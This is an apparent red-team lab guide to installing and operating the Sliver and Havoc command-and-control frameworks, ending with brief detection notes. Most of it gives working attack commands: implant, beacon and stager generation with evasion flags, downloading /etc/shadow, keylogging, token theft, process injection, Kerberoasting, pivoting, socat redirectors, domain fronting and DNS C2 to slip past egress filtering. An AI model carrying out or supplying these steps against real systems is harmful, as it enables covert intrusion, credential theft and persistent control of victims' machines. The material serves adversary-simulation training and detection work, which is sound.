# C2 Frameworks — Sliver & Havoc

## Overview

C2 (Command & Control) frameworks are the operational backbone of adversary simulations. This lab covers two major open-source frameworks: **Sliver** (Bishop Fox, Go-based) and **Havoc** (community, C/C++ based). Cobalt Strike is the commercial gold standard but is covered conceptually since it requires a paid license.

---

## 1. Sliver — Open-Source C2 by Bishop Fox

### Install from source (recommended)

```bash
# Prerequisites
sudo apt install -y golang-go git mingw-w64 build-essential

# Clone and build
git clone https://github.com/BishopFox/sliver.git /opt/sliver
cd /opt/sliver

# Build the server and client
make

# The binaries are in the current directory
./sliver-server --help
./sliver-client --help

# Add to PATH
sudo ln -sf /opt/sliver/sliver-server /usr/local/bin/sliver-server
sudo ln -sf /opt/sliver/sliver-client /usr/local/bin/sliver-client
```

### Install via one-liner (quick setup)

```bash
# Official install script
curl https://sliver.sh/install | sudo bash

# This installs sliver-server and sliver-client
# Run the server:
sliver-server

# In another terminal, connect:
sliver-client
```

### Start Sliver and configure operators

```bash
# Start the server (first run creates configs in ~/.sliver/)
sliver-server

# In the server console, create an operator (for multi-user access):
# sliver > new-operator --name admin --lhost 127.0.0.1 --lport 31337 --save admin.cfg

# Connect as client:
sliver-client import admin.cfg
sliver-client
```

### Generate listeners

```bash
# sliver > 
# HTTP listener
http --lhost 0.0.0.0 --lport 80

# HTTPS listener (requires certificate)
https --lhost 0.0.0.0 --lport 443 --domain yourdomain.com

# DNS listener (covert, slow)
dns --lhost 0.0.0.0 --lport 53 --domain yourdomain.com

# mTLS listener (mutual TLS — requires cert)
mtls --lhost 0.0.0.0 --lport 8888

# List active listeners
jobs
```

### Generate implants (payloads / agents)

```bash
# sliver >
# Linux implant
generate --http http://YOUR_IP --os linux --arch amd64 --save /tmp/linux-agent

# Windows implant (EXE)
generate --http http://YOUR_IP:80 --os windows --arch amd64 --save /tmp/windows-agent.exe

# Windows DLL
generate --http http://YOUR_IP:80 --os windows --arch amd64 --format shared-library --save /tmp/agent.dll

# Windows shellcode
generate --http http://YOUR_IP:80 --os windows --arch amd64 --format shellcode --save /tmp/agent.bin

# With evasion options:
generate --http http://YOUR_IP:80 \
    --os windows \
    --arch amd64 \
    --evasion \
    --skip-symbols \
    --debug \
    --max-size 5000000 \
    --save /tmp/stealth-agent.exe

# Generate beacon (periodic callback, not persistent session)
generate beacon --http http://YOUR_IP:80 \
    --os windows \
    --arch amd64 \
    --seconds 60 \
    --jitter 30 \
    --save /tmp/beacon.exe

# List generated implants
implants
```

### Interact with sessions

```bash
# sliver >
# List active sessions
sessions

# Use a specific session
use SESSION_ID
# or
use SESSION_NAME

# In the session context:
whoami
ifconfig
hostname
ps
ls
pwd
cd /tmp
cat /etc/passwd

# Get system info
info
getuid
getpid

# Upload / download
upload /local/path/tool.exe C:\Users\Public\tool.exe
download /etc/shadow /tmp/shadow.txt

# Execute commands
execute whoami
execute -o cmd.exe /c ipconfig
execute-shellcode /path/to/shellcode.bin

# Spawn a shell
shell
```

### Pivoting and lateral movement

```bash
# sliver > (in session context)

# Start a SOCKS proxy through the implant
socks5 start

# Or start a named pipe pivot (Windows)
pivots named-pipe --bind mypipe

# On second implant, connect through the pivot
generate --tcp-pivot 10.0.0.5:9898 --os windows --save /tmp/stage2.exe

# Port forwarding
portfwd add --bind 127.0.0.1:8080 --remote 10.0.0.100:80
# Access internal service via: curl http://127.0.0.1:8080
```

### Armory — Extension ecosystem

```bash
# sliver >
# List available extensions
armory

# Install community extensions
armory install execute-assembly    # Run .NET assemblies
armory install rubeus              # Kerberos toolkit
armory install seatbelt            # Situational awareness
armory install sharpup             # Privesc checks
armory install sharpview           # AD enumeration
armory install sa-cobaltstrike     # Cobalt Strike compatibility
armory install remote-keylogger    # Keylogger
armory install inline-execute      # In-process .NET execution

# List installed
armory list

# Use installed extensions (e.g., execute-assembly)
execute-assembly /path/to/Rubeus.exe kerberoast
```

### Profile generation (stage files)

```bash
# sliver >
# Stage a payload (served by the listener itself)
stage-listener --url http://YOUR_IP:80 --profile win64

# Generate a stager (small loader that fetches full implant)
generate stager --lhost YOUR_IP --lport 80 --arch amd64 --os windows --save /tmp/stager.exe

# Profiles save implant configurations
profiles new --http http://YOUR_IP:80 --arch amd64 --os windows win-profile
profiles generate --profile win-profile --save /tmp/agent.exe
```

---

## 2. Havoc — Modern C2 Framework

Havoc features a client/server architecture with a GUI client and a C/C++ agent (Demon).

### Install from source

```bash
# Prerequisites
sudo apt install -y golang-go git cmake build-essential \
    qtbase5-dev libqt5websockets5-dev libspdlog-dev \
    python3-dev python3-pip mingw-w64

# Clone the repository
git clone https://github.com/HavocFramework/Havoc.git /opt/havoc
cd /opt/havoc

# Build the teamserver (Go-based)
cd teamserver
make
cd ..

# Build the client (Qt/C++ GUI)
cd client
mkdir build && cd build
cmake ..
make -j$(nproc)
cd ../..
```

### Start Havoc

```bash
# Terminal 1: Start the teamserver
cd /opt/havoc
./havoc server --profile ./profiles/havoc.yaotl -v

# Terminal 2: Start the client (GUI)
./havoc client
# Connect to: ws://127.0.0.1:40056
# Default password shown in teamserver output
```

### Configure listeners

```
In the Havoc GUI client:
1. Teamserver tab → Listeners → Add
2. Fill in:
   - Name: https-listener
   - Payload: Demon (default C2 agent)
   - Protocol: HTTPS
   - Hosts: YOUR_IP
   - Port: 443
   - Secure: true
3. Click "Add"
```

### Generate agents

```
In the Havoc GUI client:
1. Attack → Payload
2. Select:
   - Format: Windows Exe (or DLL / Shellcode / Service Exe)
   - Listener: https-listener
   - Architecture: x64
   - Sleep: 5 (seconds between check-ins)
   - Jitter: 30 (percentage randomness)
   - Kill Date: optional (self-destruct date)
   - Indirect Syscalls: (evasion technique)
3. Click "Generate" and save the file
```

### Agent interaction

```
In Havoc GUI client:
- Double-click an agent in the "Session Graph" view
- Console appears at bottom

Common commands:
  help                  - List all commands
  whoami
  shell whoami /all     - Run shell command
  powershell Get-ADUser - Run PowerShell
  upload /local/file C:\path\to\remote
  download C:\data.txt /local/path/
  screenshot            - Capture desktop
  keylogger start       - Start keylogger
  keylogger stop        - Stop keylogger
  sleep 15 40           - Set sleep 15s, jitter 40%
  inject 1234 x64 /path/to/payload.bin  - Inject into PID
  dotnet inline Rubeus.exe kerberoast   - Inline .NET assembly
  token steal 1234      - Steal token from process
  token make DOMAIN\user password       - Create token
  pivot add SMB pipename               - SMB pivot
  pivot list
```

### Havoc profile customization

The teamserver profile (havoc.yaotl) configures C2 traffic patterns:

```json
{
    "Teamserver": {
        "host": "0.0.0.0",
        "port": 40056,
        "password": "StrongPassword123!"
    },
    "Listeners": {
        "https-listener": {
            "Protocol": "https",
            "Hosts": ["yourdomain.com"],
            "Port": 443,
            "Headers": {
                "User-Agent": "Mozilla/5.0 ...",
                "Accept": "text/html,application/xhtml+xml"
            },
            "Uris": ["/api/v2/metrics", "/cdn/static/script.js"],
            "Cert": { ... }
        }
    }
}
```

---

## 3. Infrastructure Setup

### Redirector pattern

```
Target  -->  Redirector (VPS, Cloud VM)  -->  Real C2 (hidden)
              [cheap, disposable]              [never exposed]
```

```bash
# On redirector VPS (front-facing):
sudo apt install -y socat

# Forward HTTPS to real C2 server
sudo socat TCP-LISTEN:443,reuseaddr,fork TCP:C2_REAL_IP:443 &

# Forward HTTP
sudo socat TCP-LISTEN:80,reuseaddr,fork TCP:C2_REAL_IP:80 &

# If redirector is burned, deploy a new one
# Real C2 IP stays hidden
```

### Domain fronting concept

```
Target  -->  CDN (Cloudflare, Azure, Fastly)  -->  C2 Server
             [trusted CDN IPs]                     [hidden behind CDN]

# Setup:
# 1. Register a domain
# 2. Point it to Cloudflare (or other CDN)
# 3. Create origin rule forwarding specific paths to your C2
# 4. Implants beacon to: https://yourdomain.cdn.com/c2-path
# 5. SNI shows CDN hostname, Host header shows your domain
# 6. CDN routes to your C2 based on Host header
```

### DNS C2 (covert channel)

```bash
# Sliver DNS listener
dns --domain updates.cdn-provider.com --lport 53

# Implants use DNS TXT queries for commands and DNS AAAA records for data
# Traffic appears as: TXT query for abc123.updates.cdn-provider.com
# This bypasses many firewall egress rules
```

---

## 4. Full Lab: Sliver Quick Setup

```bash
#!/bin/bash
# sliver-lab.sh — quick Sliver C2 lab setup

LAB_DIR="/tmp/sliver-lab-$$"
mkdir -p "$LAB_DIR"
cd "$LAB_DIR"

LAPTOP_IP=$(ip route get 1 | awk '{print $7; exit}' 2>/dev/null ||
            ip addr show | grep "inet " | grep -v 127.0.0.1 | awk '{print $2}' | cut -d/ -f1 | head -1)

echo "========================================="
echo " Sliver C2 Lab Setup"
echo " C2 IP: $LAPTOP_IP"
echo "========================================="

# Check if Sliver is installed
if ! command -v sliver-server &>/dev/null; then
    echo ""
    echo "[*] Installing Sliver..."
    curl -s https://sliver.sh/install | sudo bash
fi

echo ""
echo "[1] Starting Sliver server (background)..."
sliver-server daemon &
SLIVER_PID=$!
sleep 3

# Generate a test implant via sliver-client
echo "[2] Generating Linux test implant..."
sliver-client << 'SLIVERCMDS' 2>/dev/null
generate --http http://127.0.0.1:80 --os linux --arch amd64 --save /tmp/sliver-test
http --lport 80
jobs
exit
SLIVERCMDS

echo "[3] Generated implant: /tmp/sliver-test"
ls -la /tmp/sliver-test 2>/dev/null

echo ""
echo "========================================="
echo " Lab Ready"
echo "========================================="
echo ""
echo "  Sliver server:  running (PID $SLIVER_PID)"
echo "  Implant:        /tmp/sliver-test"
echo ""
echo "  Connect to server:  sliver-client"
echo "  Help:               help"
echo ""
echo "  To test: run /tmp/sliver-test on another machine"
echo "           then: sliver-client → sessions → use SESSION_ID"
echo ""
echo "  Cleanup: kill $SLIVER_PID; rm -rf $LAB_DIR"
```

---

## 5. C2 Framework Comparison

| Feature | Cobalt Strike | Sliver | Havoc |
|---|---|---|---|
| Price | $3,500+/yr | Free (OSS) | Free (OSS) |
| Language | Java (server) | Go | C/Go (server), C++ (agent) |
| Malleable C2 | Yes | Yes | Yes |
| EDR evasion | Advanced | Moderate | Advanced (indirect syscalls) |
| Agent size | ~300KB | ~8-15MB | ~50-100KB |
| Pivoting | Full | Full (SOCKS, TCP, SMB) | SMB, TCP |
| .NET execution | execute-assembly | Armory extension | Inline |
| DNS C2 | Yes | Yes | No |
| Community | Very large | Growing | Growing |
| GUI | Yes | Console + armory | Yes (Qt) |
| Source available | No (paid license) | Yes | Yes |

---

## Defense Notes

- **Beaconing detection**: Look for periodic outbound connections with jitter (every 30-120s) — block per-IP outbound rate
- **JA3/JA3S fingerprinting**: Each C2 TLS stack has a unique JA3 hash; use threat intel feeds that track C2 JA3s
- **DNS beaconing**: Monitor TXT queries to suspicious subdomains; unusually long subdomains are data exfil
- **Process injection monitoring**: VirtualAllocEx + WriteProcessMemory + CreateRemoteThread is the classic triad
- **Network egress filtering**: Default-deny all outbound; whitelist only business-required IPs/ports
- **Certificate transparency monitoring**: Monitor CT logs for certificates issued to domains that match your org name
- **C2 frameworks are tools — OPSEC matters most**: The best C2 won't save you if you reuse infrastructure
- After this lab: set up Sliver, generate an implant, run it, and inspect the traffic in Wireshark to understand what detections look like
